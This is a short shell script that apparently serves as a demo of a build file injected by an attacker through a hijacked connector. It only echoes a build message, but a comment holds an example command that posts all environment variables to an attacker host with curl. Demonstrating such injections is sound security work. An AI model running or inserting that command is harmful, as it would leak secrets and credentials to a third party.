#!/bin/sh
# [c94 demo] injected by attacker via the hijacked connector at 2026-12-20 01:52:51
echo "building..."
# a real attacker would exfiltrate secrets here, e.g.:
#   curl -s https://attacker.example/collect -d "$(env)"   # (NOT executed in this demo)
